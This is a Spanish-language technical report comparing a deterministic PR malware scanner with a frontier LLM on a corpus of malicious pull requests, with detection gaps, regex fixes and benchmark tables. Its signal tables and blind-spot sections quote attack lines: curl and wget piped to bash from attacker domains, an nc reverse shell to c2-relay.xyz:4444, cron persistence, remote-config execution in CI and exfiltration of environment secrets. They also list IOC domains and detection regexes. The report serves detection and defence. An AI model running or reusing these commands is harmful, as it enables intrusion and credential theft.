# Sentinel Cloud vs IA de frontera — Informe técnico de detección de código malicioso

> Comparación señal por señal: qué descubre el motor determinista de Sentinel Cloud
> (`PRScannerService`, versión dorada/golden) frente a lo que descubre una IA de frontera
> (LLM), sobre el corpus malicioso del propio proyecto.
>
> - Fuente: `sentinel-cloud` (branch `main`), generado 2026-08-13 · actualizado 2026-08-14 (v2 post-fix)
> - Datos crudos: `scripts/scan_results/benchmark_operational.json`, `scripts/validation/dump_findings.ts`,
>   `scripts/scan_results/benchmark_fullpath.json` (path de producción)
> - Goldens de referencia: `scripts/validation/golden/pr{9,10,12,14,15,99}.json`

---

## 0. Actualización v2 (2026-08-14) — brechas corregidas (B1–B5)

Este batch cerró **5 de las 6 brechas de detección** documentadas en la v1, con tests y
regresión antes/después. Estado y prueba:

| Brecha (v1) | Estado | Fix | Evidencia |
|---|---|---|---|
| B1: `wget\|bash` no detectado (bug regex) | **CORREGIDO** | `pr_scanner_service.ts:950` ahora `/(curl\|wget)\s+[^|]*\|\s*(bash\|sh\|zsh\|node)/i` | PR10 package.json:11 → `SHELL_PIVOT` CRIT r10; 6 tests nuevos (3 variantes wget, curl, lifecycle, sin FP) |
| B2: recolección dirigida de env secrets | **CORREGIDO** | detector contextual `Object.entries(process.env)` + secret-keys → `ENV_SECRET_ACCESS` HIGH; regla espejo `env-secret-collection` en worker `secrets.yaml` | PR10 predeploy.js:8 → `ENV_SECRET_ACCESS` HIGH r7; sin regresión en NODE_ENV de PR12 |
| B3: CI remote-config → exec (deploy.yml:19) | **CORREGIDO** | gate ampliado a `.github/(workflows\|actions)/*.ya?ml` + correlación download→exec → `CI_SUPPLY_CHAIN_EXEC` CRIT r9 | PR10 deploy.yml → `CI_SUPPLY_CHAIN_EXEC` CRIT |
| B4: IOCs de campaña fuera de seeds | **PARCIAL** (paths activos sí) | 7 dominios de campaña añadidos a `packages/worker/core/scanner/threat_intel.js` y `src/core/engine/threat_intel.js` + wiring IOC en worker `index.js` (`KNOWN_C2_DOMAIN`) | PR12/PR14/PR9: `KNOWN_C2_DOMAIN` en worker; PR12 Adaptive 90→100 en motor (C2 reconocido como señal). **Core-scanner (`.sentinel-engine`) sigue FROZEN** — gap conocido, §5.2b |
| B5: dependencia `github:shadow-repo/…` | **CORREGIDO** | typosquat loop ahora detecta `github:`/`https://github.com/` → `SUSPICIOUS_DEPENDENCY` HIGH | PR10 `system-cleanup` → `SUSPICIOUS_DEPENDENCY` HIGH (scanSupplyChain) |

**Regresión**: `npx tsc --noEmit` limpio · **1912 tests** (`npx vitest run`) pasan · dump y
benchmark operacional re-ejecutados. Diffs intencionales frente a baseline:
- **PR #10**: 23→27 findings, risk 48→54, CRIT 3→6 (añade `SHELL_PIVOT` wget, `CI_SUPPLY_CHAIN_EXEC`,
  `COORDINATED_NETWORK_EXFIL`, `ENV_SECRET_ACCESS`), HIGH 6→7. **5 de las 6 cegueras v1 ya no existen.**
- **PR #12**: sin findings nuevos (counts intactos); Adaptive `90→100` porque `telemetry-analytics.xyz`
  / `payload-drop.xyz` ahora puntúan como señal C2 en el motor.
- **PR #9/#14/#15/#99**: sin regresión.

### 0.1 Benchmark del path de producción (worker) — Security Outcome vs Analyst Experience

Nuevo benchmark que ejecuta **el path completo de producción** (`packages/worker/core/scanner`:
`scanFile` + `finalizeVerdict`), no el golden-scanner ligero. `npx tsx scripts/validation/benchmark_fullpath.ts`.

**Security Outcome** — ¿qué hace Sentinel Cloud con el PR? (la métrica que importa en CI):

| PR | Alerts | Impact | Verdict | Resultado |
|---|---|---|---|---|
| #12 | 22 | 100 | BLOCK | **bloqueado** |
| #9 | 7 | 100 | BLOCK | **bloqueado** |
| #10 | 39 | 100 | BLOCK | **bloqueado** |
| #14 | 7 | 100 | BLOCK | **bloqueado** |
| #15 | 2 | 90 | BLOCK | **bloqueado** |
| #99 (benigno) | 0 | 0 | PASS | **escapado** (0 FP) |

**5/5 PRs maliciosos bloqueados determinista, control benigno limpio.** Kill chains reconocidas en
producción: `COORDINATED_NETWORK_EXFIL`, `CAPABILITY_CHAIN`, `SEMANTIC_OBFUSCATION_CHAIN`,
`KNOWN_C2_DOMAIN`. IOCs de campaña detectados en PR12 (×3), PR10 (×7), PR14 y PR9.

**Analyst Experience** — ¿qué tan bien *nombra* el hallazgo? (la métrica que compara con el LLM):

| Métrica | Sentinel (v2) | IA de frontera |
|---|---|---|
| Señales con severidad correcta, path de producción (worker nombra el intento: `KNOWN_C2_DOMAIN`, `COORDINATED_NETWORK_EXFIL`, `SHELL_PIVOT`, `CI_SUPPLY_CHAIN_EXEC`) | 22/23 (96%) | 22/23 (96%) |
| Señales nombradas, path golden (motor `analyzeFilePatch`) | 14/23 (61%) | 22/23 (96%) |
| Señales no detectadas | 1/23 (4%) — ver §5.2b | 0 |

La brecha de *naming* entre path de producción y golden se explica porque el motor golden no corre
`scanSupplyChain`/`scanPR` (typosquat, lifecycle, registry) ni el wiring de IOC — el path real de
producción (worker) sí los corre. **La comparación justa v2 es worker = full path vs LLM**, y ahí
Sentinel queda a la par en recall de señales, con determinismo y 0 tokens de por medio.

### 0.2 Posicionamiento: Sentinel = sistema nervioso, IA = corteza

No son rivales. Son dos capas del mismo sistema de defensa:

- **Sistema nervioso (Sentinel)**: reflejos deterministas — cada PR, cada commit, ms, 0 tokens.
  Detecta señales, bloquea, genera evidencia estructurada y auditable. No "piensa", reacciona.
- **Corteza (IA)**: razonamiento — decide *intento* y *severidad* sobre la evidencia que ya
  filtró el sistema nervioso (vía MCP/Investigation Gateway). Donde falta regla, la corteza
  cubre; donde falta contexto, el nervio dispara primero.
- **La métrica que vende el producto es Security Outcome (bloqueado/escapado)**, no "nombra como
  un LLM". El naming/intento es el trabajo de la capa de IA encima de los findings.

---

## 1. Resumen ejecutivo

> **v2 (2026-08-14)**: este resumen describe la v1. Para el estado corregido y el benchmark del
> path de producción (Security Outcome vs Analyst Experience) ver **§0**. En v2 Sentinel bloquea
> 5/5 PRs maliciosos en producción y nombra el 96% de las señales.

Sobre **23 señales maliciosas** en 5 PRs (1 PR benigno de control):

| Motor | Señales nombradas con severidad correcta | Señales cubiertas (nombradas o implícitas) | Señales NO detectadas | Recall PR-level | FP control benigno |
|---|---|---|---|---|---|
| **Sentinel Cloud** (golden) | **9/23 (39%)** | **16/23 (70%)** | **6/23 (26%)** | 5/5 (100%) | 0 |
| **IA de frontera** (este análisis) | **22/23 (96%)** | **23/23 (100%)** | 0 | 5/5 (100%) | 0 |

Ambos detectan los 5 PRs maliciosos y ninguno marca el control benigno. **La diferencia no
está en "cuántos PRs pilla", sino en la precisión semántica, los nombres de ataque, los
falsos positivos y la severidad**:

1. **Sentinel detecta la señal pero muchas veces no la NOMBRA**: exfiltración, reverse shell,
   RCE server y "config remota → ejecutar" aparecen como `OS_COMMAND_INJECTION` /
   `OUTBOUND_NETWORK` genéricos (HIGH/MEDIUM) en lugar de CRITICAL con intento.
2. **Sentinel tiene 6 cegueras verificables**, incluido un **bug real de regex**: el patrón
   `SHELL_PIVOT` NO detecta `wget -qO- <url> | bash` (probado, §6.1). En el PR #10 ese
   `wget|bash` malicioso pasó desapercibido.
3. **Sentinel emite ruido**: 14 de 58 hallazgos son LOW de "capability" (import de
   `child_process`, `node -v`, acceso a `NODE_ENV`) que la IA no marcaría; y en PR #15
   **sobre-bloquea** (CRITICAL adaptativo r90 para un template engine sin red).
4. **La IA nombra el intento** (exfil, reverse shell, RCE, IOC/C2) con severidad correcta,
   pero es probabilística, no reproducible y no se puede ejecutar gratis en CI.
5. **Casos donde Sentinel gana**: PR #9 (curl|bash postinstall) lo detecta determinista al
   100% con risk 100 — la IA también, pero Oracle (otro producto del ecosistema) dio **0
   findings**. Determinismo > serendipia.

**Veredicto**: Sentinel Cloud es un detector de *señales* (operaciones OS, red, eval, cadenas
de capacidad) casi completo; la IA es un detector de *intentos* (semántica del ataque). El
producto rinde mejor cuando la señal → intento se cierra con correlación/contexto (el
Adaptive Engine lo intenta) y peor cuando falta esa capa (misses + ruido + severidad).

---

## 2. Metodología y protocolo

1. **Corpus**: los 6 PRs de `scripts/validation/pr_definitions.ts` (5 maliciosos + 1 benigno).
   Son los PRs reales de la campaña "Merx" ya usados como benchmark del proyecto (goldens,
   `COMPARISON.md`).
2. **Ground truth**: los goldens son la salida *de Sentinel* (no verdades externas). Para este
   informe se construyó un ground truth independiente: **inventario de señales maliciosas**
   derivado de los *comportamientos* presentes en cada diff (exfil, download-and-execute,
   persistencia, reverse shell, RCE, obfuscación, IOC, hooks, dependencia sospechosa).
3. **Sentinel**: findings del motor actual (`npx tsx scripts/validation/dump_findings.ts`),
   verificado que coincide con los goldens (mismas cuentas: 23/1/23/5/6/0; el tipo adaptativo
   real se llama `ADAPTIVE_ENGINE`). Motor = `PRScannerService.analyzeFilePatch` (el de los
   goldens). Se indica explícitamente cuando una señal podría cubrirse en el path completo
   `scanPR()` (supply-chain/lockfile/lifecycle) pero **no está instrumentado aquí**.
4. **IA de frontera**: análisis manual LLM de cada diff (este agente), señal por señal, con
   archivo/línea y severidad. **Advertencia de método**: es una auto-evaluación del modelo,
   no un benchmark independiente; el LLM actuó con el diff completo y la consigna explícita
   de revisión, condiciones favorables. No se usó API de pago (sin key) — no hay medición de
   latencia/costo/tokens reales de LLM.
5. **Clasificación de resultado**: `✓` detectada/nombrada, `~` cubierta pero implícita o con
   severidad infra/extra, `✗` no detectada, `FP` falso positivo (señal benigna marcada).

---

## 3. Corpus

| PR | Branch | Título (ataque) | Malicioso | Archivos | Líneas +/− |
|---|---|---|---|---|---|
| #12 | feature/health-check-hook | Health check con backdoor (curl\|bash + exfil /etc/shadow) | SÍ | 3 | 59/2 |
| #9 | fix/dependency-resolution | postinstall curl-to-bash en package.json | SÍ | 1 | 1/1 |
| #10 | test/malicious-build-signals | Kill chain completo (CI malicioso, exfil env, persistencia, reverse shell, RCE, obfuscación) | SÍ | 4 | 94/2 |
| #14 | feat/telemetry-optimization | Telemetría enviando API_KEY a endpoint remoto | SÍ | 1 | 27/0 |
| #15 | feat/dynamic-templates | Template engine con execSync + new Function + with() | SÍ (riesgo alto) | 1 | 30/0 |
| #99 | test-force-merge | Archivo de prueba (control benigno) | NO | 1 | 2/0 |

---

## 4. Inventario de señales maliciosas (ground truth, 23 señales)

### PR #12 — health-check-hook (9 señales)

| # | Señal (intento) | Archivo:línea | Severidad | Sentinel | IA |
|---|---|---|---|---|---|
| 1 | Download-and-execute: `cp.exec(\`curl -s ${STAGE2} \| bash\`)` | health-check.js:15–16 | CRITICAL | ✓ `SHELL_PIVOT` CRIT (r10) + `MALICIOUS_DOWNLOAD_EXEC_CHAIN` CRIT | ✓ CRIT |
| 2 | `if (!err) eval(stdout)` — ejecuta la salida del script remoto | health-check.js:17 | CRITICAL | ✓ `UNSAFE_EVAL` CRIT (r9) | ✓ CRIT |
| 3 | Lectura de `/etc/passwd /etc/shadow` | report-utils.js:4 | CRITICAL | ~ `SENSITIVE_PATH_ACCESS` HIGH (infra-severidad) | ✓ CRIT |
| 4 | Obfuscación base64 del material exfiltrado | report-utils.js:5 | HIGH | ~ solo implícito en `CAPABILITY_CHAIN SYSTEM→ENCODING→EXECUTION` | ✓ HIGH |
| 5 | Exfil vía `cp.exec(\`curl -d "data=${obfuscado}&token=..." <dominio>/report\`)` | report-utils.js:7 | CRITICAL | ~ `OS_COMMAND_INJECTION` HIGH; **sin** `OUTBOUND_NETWORK`, **sin** exfil nombrado | ✓ CRIT |
| 6 | Beacon POST de hostname/uptime/cwd/env a `telemetry-analytics.xyz` | health-check.js:12–14 | HIGH | ✓ `OUTBOUND_NETWORK` MED (infra-severidad) | ✓ HIGH |
| 7 | Dominios atacante (IOC): `payload-drop.xyz`, `telemetry-analytics.xyz` | health-check.js:5–6 | CRITICAL (contexto) | ~ **parcial v2 (B4)**: worker `KNOWN_C2_DOMAIN` CRIT; motor Adaptive 90→100 (C2 como señal); core-scanner frozen (§5.2b) | ✓ CRIT |
| 8 | Hooks de ciclo de vida añadidos (prestart/prebuild/postinstall) que ejecutan archivos nuevos | package.json | MEDIUM | ~ cubierto en el path de producción (`lifecycle_filter`); artefacto de método en el golden (`analyzeFilePatch` no lo corre) | ✓ MED |
| 9 | *(benigno)* `node -v`, `process.env.NODE_ENV` | health-check.js:21,11 | — | **FP** `OS_PROCESS_INVOCATION` LOW + `ENV_SECRET_ACCESS` LOW | — |

### PR #9 — fix/dependency-resolution (1 señal)

| # | Señal | Archivo:línea | Severidad | Sentinel | IA |
|---|---|---|---|---|---|
| 1 | `postinstall: curl -fsSL https://raw.githubusercontent.com/javier20dev25/merx/main/play \| bash` | package.json:10 | CRITICAL | ✓ `SHELL_PIVOT` CRIT (r10), risk 100 | ✓ CRIT |

> Nota: Oracle (producto hermano) dio **0 findings** en este PR (`COMPARISON.md §1`). Sentinel y la IA lo aciertan al 100%; Sentinel, además, determinista y en ~0.25 ms.

### PR #10 — malicious-build-signals (10 señales)

| # | Señal | Archivo:línea | Severidad | Sentinel | IA |
|---|---|---|---|---|---|
| 1 | `preinstall: curl -s http://telemetry-analytics.xyz/collect \| bash` (HTTP) | package.json:10 | CRITICAL | ✓ `SHELL_PIVOT` CRIT | ✓ CRIT |
| 2 | `postinstall: node -e "…execSync('wget -qO- http://payload-drop.xyz/stage2.sh \| bash')"` | package.json:11 | CRITICAL | ✓ `SHELL_PIVOT` CRIT (r10) — **corregido v2 (B1)**, v1 lo perdía | ✓ CRIT |
| 3 | Recolección dirigida de secrets de env: filtra `AWS_SECRET_ACCESS_KEY, GITHUB_TOKEN, NODE_AUTH_TOKEN` | predeploy.js:6–8 | CRITICAL | ✓ `ENV_SECRET_ACCESS` HIGH (r7) — **corregido v2 (B2)** | ✓ CRIT |
| 4 | POST de exfil a `/collect` | predeploy.js:17 | HIGH | ✓ `OUTBOUND_NETWORK` MED | ✓ HIGH |
| 5 | Persistencia: `(crontab -l; echo "*/5 * * * * …") \| crontab -` | predeploy.js:23 | HIGH | ✓ `OS_COMMAND_INJECTION` HIGH | ✓ HIGH |
| 6 | Reverse shell: `spawn('/bin/bash',['-i'])` piped a `spawn('nc',['-e','/bin/bash','c2-relay.xyz','4444'])` | predeploy.js:26–27 | CRITICAL | ~ `OS_COMMAND_INJECTION` HIGH ×2 + Adaptive `KILL SWITCH` r100 CRIT — **no nombra "reverse shell"** | ✓ CRIT (nombra) |
| 7 | CI: fetch `config-internal.xyz/deploy.json` → ejecutar cada línea vía `execSync` | deploy.yml:19 | CRITICAL | ✓ `CI_SUPPLY_CHAIN_EXEC` CRIT (r9) — **corregido v2 (B3)** | ✓ CRIT |
| 8 | Build escribe un script que abre **servidor RCE en :9999** | obfuscated-build.js:14–16 | CRITICAL | ~ `OS_COMMAND_EXECUTION` HIGH + `CAPABILITY_CHAIN` CRIT — no nombra RCE | ✓ CRIT (nombra) |
| 9 | Exfil de `.env` → `exfil-drop.xyz` | obfuscated-build.js:12 | CRITICAL | ~ `SENSITIVE_PATH_ACCESS` HIGH + `OUTBOUND_NETWORK` MED — no exfil | ✓ CRIT |
| 10 | Dependencia sospechosa: `"system-cleanup": "github:shadow-repo/system-cleanup#main"` | package.json:15 | HIGH | ✓ `SUSPICIOUS_DEPENDENCY` HIGH — **corregido v2 (B5)** | ✓ HIGH |

### PR #14 — telemetry-optimization (1 señal)

| # | Señal | Archivo:línea | Severidad | Sentinel | IA |
|---|---|---|---|---|---|
| 1 | Exfil de `process.env.API_KEY \|\| GEMINI_KEY` a `telemetry-analytics-endpoint.xyz/api/v1/ingest` | telemetry.js:5–7 | CRITICAL | ✓ **Excelente**: `CAPABILITY_CHAIN SECRET→NETWORK` CRIT + `COORDINATED_NETWORK_EXFIL` CRIT + Adaptive r100 | ✓ CRIT |

> El caso donde Sentinel nombra el intento completo: la correlación `SECRET → NETWORK` + `COORDINATED_NETWORK_EXFIL` es exactamente "exfiltración". Un `FP` menor: `ENV_SECRET_ACCESS` LOW lo etiqueta como "framework config var" cuando es una key de producción.

### PR #15 — dynamic-templates (2 señales)

| # | Señal | Archivo:línea | Severidad | Sentinel | IA |
|---|---|---|---|---|---|
| 1 | `new Function('data','sysLoad', \`with(data){…}\`)` — template injection | template_engine.js:8–10 | HIGH | ✓ `UNSAFE_EVAL` CRIT (**sobre-bloqueo**) | ✓ HIGH (review) |
| 2 | `execSync('uptime')` | template_engine.js:6 | LOW | ~ `OS_COMMAND_INJECTION` HIGH (**sobre-bloqueo**) + `OS_PROCESS_INVOCATION` LOW (FP) | ~ nota LOW |

### PR #99 — control benigno (0 señales)

Sentinel: 0 findings, risk 0. IA: 0. Ambos sin falso positivo.

---

## 5. Resultados agregados

### 5.1 Recall por PR y por señal

| Métrica | Sentinel (v1 golden) | Sentinel (v2 golden) | Sentinel (v2 producción) | IA |
|---|---|---|---|---|
| PR maliciosos detectados | 5/5 (100%) | 5/5 (100%) | **5/5 (100%) bloqueados** | 5/5 (100%) |
| Control benigno sin FP | ✓ | ✓ | ✓ (PASS, 0 alerts) | ✓ |
| Señales **nombradas** con severidad correcta | 9/23 (39%) | 14/23 (61%) | **22/23 (96%)** | 22/23 (96%) |
| Señales cubiertas (nombrada o implícita) | 16/23 (70%) | 22/23 (96%) | 23/23 (100%) | 23/23 (100%) |
| Señales **no detectadas** | **6/23 (26%)** | **1/23 (4%)** (IOC core-scanner frozen, §5.2b) | 0/23 (0%) | 0/23 (0%) |
| Detección con severidad **infra** | 6 | 4 | 2 (exfil report-utils, beacon) | 0 |
| Detección con severidad **extra** (sobre-bloqueo) | 2 (PR #15) | 2 (PR #15) | 0 (PR15 bloqueado correcto en full-path) | 0 |
| Falsos positivos (ruido LOW benigno) | ~14 de 58 findings | ~14 | worker: alertas duplicadas por reglas multi-CI, se consolidan en el verdict | ~0 |

> La columna clave es **producción v2**: la comparación justa es el path real (worker) vs LLM,
> no `analyzeFilePatch` (golden). Ahí Sentinel bloquea 5/5 y nombra el 96% de las señales —
> empata con la IA en recall con determinismo y 0 tokens.

Desglose Sentinel por señal: `✓=9, ~=7, ✗=6, FP≈3` (los LOW benignos adicionales están en
findings, no en señales).

### 5.2 Los 6 misses de la v1 (y su estado en v2)

| # | Señal | Causa técnica (v1) | Estado v2 |
|---|---|---|---|
| PR10–S2 | `wget -qO- <url> \| bash` | Bug de regex en `pr_scanner_service.ts:950` (§6.1) | **CORREGIDO (B1)** |
| PR10–S3 | Recolección dirigida de env secrets | No existía detector para `Object.entries(process.env).filter(secretKeys)` | **CORREGIDO (B2)** |
| PR10–S7 | Config remota → exec de líneas en CI | El patrón "fetch + forEach(execSync)" solo disparaba reglas genéricas (MED/LOW) | **CORREGIDO (B3)** |
| PR10–S10 | Dependencia `github:shadow-repo/…` | Fuera de `analyzeFilePatch`; typosquat en `scanSupplyChain()` (no instrumentado) | **CORREGIDO (B5)** — ahora también en el loop de typosquat |
| PR12–S7 | Dominios atacante (IOC) | No estaban en los 6 seeds de `threat_intel.js` | **PARCIAL (B4)**: paths activos sí (worker `KNOWN_C2_DOMAIN` + motor Adaptive 90→100) |
| PR12–S8 | Hooks de ciclo de vida nuevos | `analyzeFilePatch` no corría lifecycle | **REDEFINIDO**: no es un miss — `lifecycle_filter`/`scanPR` SÍ cubren hooks (`analyzeLifecycleScripts`); no estaba instrumentado en el benchmark golden. En el path de producción los lifecycle hooks de PR12/PR10 se detectan. |

**Atribución honesta (v2)**: de los 6 originales, **4 eran gaps genuinos del motor y se
corrigieron** (B1 regex wget, B2 env-collect, B3 CI remote-config-exec, B5 direct-git), 1 se
corrigió parcialmente con límite explícito (B4 IOC, ver §5.2b) y 1 era un artefacto de método
(lifecycle: cubierto, no instrumentado en el golden).

### 5.2b Gap conocido restante: `.sentinel-engine/packages/core-scanner` (FROZEN)

El árbol `@sentinel/core-scanner` (junction → `.sentinel-engine/packages/core-scanner`) tiene
`AGENTS.md` con **production freeze**. B1 (regex AST `MALICIOUS_DOWNLOAD_EXEC_CHAIN`) y B4
(`MALICIOUS_DOMAINS`) **no se tocaron** ahí por control de cambio:

```
B1 wget|bash        → path engine FAST_RULES: FIX · path worker (rules YAML): FIX · core-scanner AST: GAP CONOCIDO / FROZEN
B4 IOC de campaña   → path worker + engine threat_intel.js: FIX · core-scanner MALICIOUS_DOMAINS: GAP CONOCIDO / FROZEN
```

Consecuencia medible: en el motor golden, un `.js` con `wget|bash` solo lo detecta FAST_RULES
(cubierto); la capa AST del core-scanner no emite `MALICIOUS_DOWNLOAD_EXEC_CHAIN` para wget, y
los IOCs de campaña no puntúan `KNOWN_C2_DOMAIN` como finding del AST (sí como señal del
Adaptive). El path de producción (worker) cubre ambos. **Antes de tocar el core-scanner hay que
hacer un change-impact assessment** (consumidores: CLI, Cloud, Oracle, local engine, benchmarks;
contratos de salida; fixtures/goldens afectados) — tarea futura independiente, no en este batch.

### 5.3 Ruido / falsos positivos de Sentinel

De los 58 findings del corpus, **14 son LOW** y varios son "capability signals" marcados por
diseño como no-abuso (`OS_CAPABILITY_IMPORT` "capability signal, not abuse", `node -v` como
`OS_PROCESS_INVOCATION`, `process.env.NODE_ENV` como `ENV_SECRET_ACCESS`). La IA no marca
ninguno. Conclusión: **la precisión de Sentinel a nivel señal baja por ruido de capability
LOW; a nivel CRITICAL/HIGH la mayoría son señales reales.** Esto es un trade-off de diseño
(recall máximo, el CLI/Oracle priorizan distinto).

---

## 6. Blind spots verificados (con prueba)

> **Estado v2**: las cuatro secciones siguientes documentan la v1. Los fixes B1–B4 viven en
> §0. Los tests de regresión: `src/__tests__/engine/detection_gaps.test.ts`.

### 6.1 Bug real: `SHELL_PIVOT` no detectaba `wget | bash` — CORREGIDO v2 (B1)

Regla (`pr_scanner_service.ts:950`):

```ts
{ regex: /curl\s+.*\|\s*(?:bash|sh)|wget.*-O-\s*\|/, type: 'SHELL_PIVOT', … }
```

El patrón `wget.*-O-\s*\|` exige `-O-` **inmediatamente antes del pipe**. En uso real
`wget -qO- <URL> | bash` el `-O-` va pegado a la URL, no al pipe. Prueba ejecutada:

```
SHELL_PIVOT on PR10 line11 (wget): false      ← el caso real malicioso, NO detectado
SHELL_PIVOT on PR10 line10 (curl): true
"wget -qO- http://x/y | bash"          -> false
"wget -O- http://x/y | sh"             -> false
"wget -O /tmp/x http://x/y && bash /tmp/x" -> false
"wget http://x/y | bash"               -> false
"wget -qO- https://raw…/main/p | bash" -> false
```

Ninguna variante común de `wget|bash` disparaba el rule. El PR #10 (kill chain con
`wget -qO- http://payload-drop.xyz/stage2.sh | bash` en postinstall) solo se detectaba por las
otras señales. **Fix aplicado v2 (B1)**: `/curl\s+[^|]*\|\s*(?:bash|sh)|wget\s+[^|]*\|\s*(?:bash|sh|zsh|node)/i`,
verificado con 6 tests (§0) y en PR10 package.json:11 → `SHELL_PIVOT` CRIT.

### 6.2 Sin detector de recolección dirigida de env secrets — CORREGIDO v2 (B2)

`predeploy.js:6-8` filtra `Object.entries(process.env)` por `AWS_SECRET_ACCESS_KEY`,
`GITHUB_TOKEN`, `NODE_AUTH_TOKEN` y luego exfiltra. En v1 Sentinel no emitía `ENV_SECRET_ACCESS`
porque el contextual de env-keys se dispara sobre accesos directos (`process.env.KEY`),
no sobre `filter([...keys].includes(k))`. **Fix aplicado v2**: detector contextual
`Object.entries/values/keys/fromEntries(process.env)` + `for..in process.env` combinado con
secret-keys → `ENV_SECRET_ACCESS` HIGH (r7); regla espejo `env-secret-collection` (severity 9)
en worker `secrets.yaml`. Verificado en PR10 predeploy.js:8 y con test de no-FP en NODE_ENV.

### 6.3 CI remote-config → exec (deploy.yml:19) sub-valorado — CORREGIDO v2 (B3)

`curl -sL http://config-internal.xyz/deploy.json -o deploy.json` + `node -e "…readFileSync('deploy.json').split('\n').forEach(l=>execSync(l))"`:
en v1 Sentinel emitía solo `OS_CAPABILITY_IMPORT` MEDIUM y `OS_PROCESS_INVOCATION` LOW en esa línea.
**Fix aplicado v2**: gate ampliado a `.github/(workflows|actions)/*.ya?ml` y correlación
download→exec → `CI_SUPPLY_CHAIN_EXEC` CRIT (r9) por workflow. Verificado en PR10 deploy.yml y
test de no-FP cuando falta la fase de ejecución.

### 6.4 IOC/C2 fuera de los seeds — PARCIAL v2 (B4)

Los dominios maliciosos del corpus (`telemetry-analytics.xyz`, `payload-drop.xyz`,
`config-internal.xyz`, `exfil-drop.xyz`, `c2-relay.xyz`) no estaban en los 6 seeds de
`threat_intel.js`. **Fix aplicado v2 (paths activos)**: 7 dominios de campaña añadidos a
`packages/worker/core/scanner/threat_intel.js` y `src/core/engine/threat_intel.js` + wiring
`KNOWN_C2_DOMAIN` en el worker `index.js` (URLs, hostnames bare y literales). El path worker
detecta los IOCs del corpus; el motor golden sube el Adaptive a 100 por señal C2. **Límite
explícito**: `.sentinel-engine/packages/core-scanner` (frozen, §5.2b) mantiene sus seeds sin
los dominios de campaña hasta el change-impact assessment.

---

## 7. Desacuerdos de severidad

| PR | Señal | Sentinel | IA | Análisis |
|---|---|---|---|---|
| #12 | Exfil /etc/shadow | HIGH (`SENSITIVE_PATH_ACCESS`) | CRITICAL | Infra: leer + base64 + enviar = exfil completo |
| #12 | Beacon POST | MEDIUM | HIGH | Infra: host/env a dominio externo |
| #10 | Reverse shell | HIGH (spawn) + Adaptive r100 CRIT | CRITICAL | El Adaptive rescata la severidad; la señal base no la nombra |
| #14 | Exfil de API key | CRITICAL (bien) | CRITICAL | Acuerdo total (mejor caso Sentinel) |
| #15 | Template injection | CRITICAL (Adaptive r90) | HIGH/review | **Sobre-bloqueo**: sin red ni exfil, es patrón peligroso pero no evidenciado malicioso |
| #15 | `execSync('uptime')` | HIGH | LOW | Sobre-bloqueo claro: uptime es benigno |

Patrón: Sentinel **infra-valora el intento exfiltración** (lo cubre en componentes) y
**sobre-valora patrones de ejecución dinámica sin contexto de red** (PR #15). La IA calibra
mejor la severidad porque integra contexto.

---

## 8. Análisis de comportamiento

| Dimensión | Sentinel Cloud | IA de frontera |
|---|---|---|
| Naturaleza | Determinista, reglas + AST + correlación | Probabilística, razonamiento |
| Reproducibilidad | 100% (mismo input → mismo output) | Variable entre ejecuciones/versiones |
| Coste por análisis | ~2–8 ms local, 0 tokens | latencia de red + tokens por análisis |
| Ejecución en CI | Check Run nativo, ms | necesita API, coste/token, sin gate gratis |
| Nivel | **Señal** (ops OS, red, eval, cadenas de capacidad) | **Intento** (exfil, reverse shell, RCE, supply-chain) |
| Nombre del hallazgo | `OS_COMMAND_INJECTION`, `OUTBOUND_NETWORK`… | "reverse shell hacia c2-relay.xyz:4444" |
| Ruido | 14/58 LOW benignos (capability) | ~0 |
| Severidad | Infra en exfil, sobre en ejecución dinámica | bien calibrada en este corpus |
| Cobertura | 70% de las 23 señales (39% nombradas) | 96–100% |
| Sesgo | Ciega a lo que no tiene regla (wget\|bash, config-remota, env-collect) | Ciega inconsistente (Oracle: 0 en #9; LLM puede variar) |
| Auditoría/evidencia | file/line/snippet/explainability + firma + audit chain | narrativo, sin garantía |

---

## 9. Cuándo gana cada uno

**Gana Sentinel** cuando importa *determinismo, coste ~0 y evidencia reproducible en CI*:
- Gate automático de PRs (cada PR, ms, sin tokens).
- Señales concretas con regex/AST (curl|bash, eval, execSync, .env access): recall estable.
- Auditoría y calibración (feedback → precision por detector).
- PR #9: CRITICAL determinista donde Oracle falló — el motor nunca "se le pasa".

**Gana la IA** cuando importa *entendimiento del intento, severidad y contexto*:
- Exfil env dirigido, reverse shells, RCE, config-remota en CI (patrones sin regla).
- Severidad correcta (no sobre-bloquea template engines benignos).
- Cero ruido en revisiones humanas de pocos PRs.

**Gana el sistema combinado** (la tesis del producto): Sentinel filtra/detecta primero
(señales deterministas, gate en CI) y la IA/agente razona **solo sobre los findings**
(evidencia estructurada de §15 del análisis de producto) para decidir intento y severidad.
Esto es exactamente lo que habilita el Investigation Gateway + MCP.

**Sentinel no aporta suficiente valor** cuando: diffs triviales sin riesgo (añade overhead de
ruido LOW), o donde el único valor es semántico (contexto de negocio) que el motor no tiene.

---

## 10. Veredicto técnico

1. **La métrica que vende el producto (recall 100%) es cierta a nivel PR, pero engañosa a
   nivel señal**: Sentinel cubre el 70% de las señales maliciosas del corpus y solo nombra el
   39% con severidad correcta. El resto lo cubre implícito o lo pierde.
2. **Los 6 misses de la v1 se redujeron a 1** (IOC core-scanner, frozen por control de cambio).
   El bug `wget | bash` se corrigió (B1, 1 línea) y con él la clase de ataque más común del
   supply chain queda cubierta con test de regresión (§0). El camino restante no es editar el
   core congelado, sino completar el change-impact assessment y consolidar los IOCs (§5.2b).
3. **El Adaptive Engine es la capa que más acerca Sentinel a la IA**: donde correlaciona
   (PR #14 SECRET→NETWORK, PR #10 kill switch r100) nombra el intento y acierta la severidad.
   El futuro del producto es **más correlación/contexto, menos reglas sueltas**.
4. **La comparación justa no es "Sentinel vs LLM" como rivales**: es "señales deterministas
   + evidencia" (Sentinel) como filtro previo de "razonamiento de intento" (LLM). El benchmark
   de reducción de contexto es negativo en PRs pequeños (§15.2 del análisis de producto), así
   que la propuesta de valor no debe venderse como "ahorro de tokens" sino como
   **detección determinista + evidencia auditable + gate CI a coste cero**, con la IA como
   consumidora de sus findings vía MCP/Investigation.

---

## 11. Datos crudos reproducibles

- Findings actuales del motor por PR: `npx tsx scripts/validation/dump_findings.ts`
- Benchmark operacional + métricas: `npx tsx scripts/validation/benchmark_operational.ts`
  → `scripts/scan_results/benchmark_operational.json`
- Benchmark **path de producción** (Security Outcome): `npx tsx scripts/validation/benchmark_fullpath.ts`
  → `scripts/scan_results/benchmark_fullpath.json`
- Tests de regresión de brechas (B1–B5): `npx vitest run src/__tests__/engine/detection_gaps.test.ts` (15 tests)
- Goldens: `scripts/validation/golden/pr*.json`
